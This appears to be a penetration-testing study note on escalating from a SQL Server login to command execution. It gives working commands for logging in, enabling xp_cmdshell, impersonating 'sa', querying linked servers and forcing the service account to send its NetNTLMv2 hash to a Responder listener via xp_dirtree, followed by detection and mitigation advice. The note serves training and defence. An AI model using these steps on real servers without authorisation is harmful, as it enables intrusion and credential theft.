---
lang: en
title: "SQL Server: from a login to command execution"
date: 2026-12-27 10:20:00 +0100
categories: [OSCP Notes, Services]
tags: [oscp, mssql, databases, windows]
description: "Two authentication modes, four ways to gain rights, linked servers, and the hash of the service account."
---

## When to use this

When port 1433 answers and you have an account, or when a [SQL injection](/posts/sql-injection-by-hand/) reaches a SQL Server database.

## Quick commands

Try both kinds of accounts. `--local-auth` means an account that exists only in SQL Server:

```bash
nxc mssql 10.10.10.10 -u user -p 'password'
nxc mssql 10.10.10.10 -u sa -p 'password' --local-auth
impacket-mssqlclient corp.local/user:'password'@10.10.10.10 -windows-auth
```

Once connected, find out who you are and what is around you:

```sql
SELECT SYSTEM_USER, USER_NAME(), IS_SRVROLEMEMBER('sysadmin');
SELECT name, is_trustworthy_on, SUSER_SNAME(owner_sid) AS owner FROM sys.databases;
SELECT b.name FROM sys.server_permissions a
JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id
WHERE a.permission_name = 'IMPERSONATE';
SELECT name, is_rpc_out_enabled, is_data_access_enabled FROM sys.servers WHERE is_linked = 1;
```

If the last column of the first line is `1`, you are `sysadmin` and can run commands. Put the setting back afterwards:

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami /priv';
EXEC sp_configure 'xp_cmdshell', 0; RECONFIGURE;
```

In `impacket-mssqlclient`, `enum_impersonate`, `enum_links` and `enable_xp_cmdshell` do the same.

## How it works

SQL Server has two levels: a **login** opens the server, a **user** exists inside a database. Being `db_owner` of a database does not make you `sysadmin` of the server, but it can lead there.

| Path | Condition |
|---|---|
| Impersonation | the `IMPERSONATE` permission on a stronger login |
| Trusted database | `db_owner` of a `TRUSTWORTHY` database that belongs to a `sysadmin` |
| Linked server | the link uses a stronger account on the other side |
| Service account hash | the right to call `xp_dirtree`, often open to all |

### Impersonation

```sql
EXECUTE AS LOGIN = 'sa';
SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin');
REVERT;
```

After each change of identity, look at the permissions again: the next login may open another one.

### Linked servers

A link runs queries on another server, with the account set by the administrator. Two syntaxes, which depend on two different options:

```sql
SELECT * FROM OPENQUERY([SRV02], 'SELECT SYSTEM_USER, IS_SRVROLEMEMBER(''sysadmin'')');
EXEC ('SELECT SYSTEM_USER') AT [SRV02];
```

`OPENQUERY` needs *data access*, on by default, and only returns results. `EXEC ... AT` needs *RPC Out*, often off. Inside a quoted query, each quote is doubled, and again at each level.

### The hash of the service account

Without any special role, the server can be made to connect to you. Listen first:

```bash
sudo responder -I tun0
```

```sql
EXEC master..xp_dirtree '\\10.10.14.5\share';
```

The NetNTLMv2 response you receive is that of the account running SQL Server, not yours. If it is a domain account with a weak password, it can be cracked. If the service uses a virtual account, the machine account answers and cracking is useless.

### After command execution

The service account almost always has `SeImpersonatePrivilege`. See [the note on token privileges](/posts/windows-token-privileges/).

## Common mistakes

- **A valid domain account refused.** Add `-windows-auth`, or remove `--local-auth`.
- **Concluding from the list of `sysadmin` members.** It shows Windows groups, not the people inside them.
- **`Incorrect syntax near '\'`.** The name of a named instance goes in brackets: `[SRV02\INSTANCE]`.
- **Leaving `xp_cmdshell` enabled.** Note its first state, and restore it.

## Detection and mitigation

- Disable `sa`, prefer Windows authentication, and run the service with a gMSA or a virtual account.
- Review `IMPERSONATE` permissions, `TRUSTWORTHY` databases and the accounts used by linked servers.
- Remove public execution of `xp_dirtree` after testing, and block outbound SMB.
- Alert on changes to `xp_cmdshell` (event 15457) and on `sqlservr.exe` starting `cmd.exe` or PowerShell.

## References

- [xp_cmdshell (Microsoft)](https://learn.microsoft.com/sql/relational-databases/system-stored-procedures/xp-cmdshell-transact-sql)
- [TRUSTWORTHY database property (Microsoft)](https://learn.microsoft.com/sql/relational-databases/security/trustworthy-database-property)
- [MITRE ATT&CK T1505.001: SQL Stored Procedures](https://attack.mitre.org/techniques/T1505/001/)
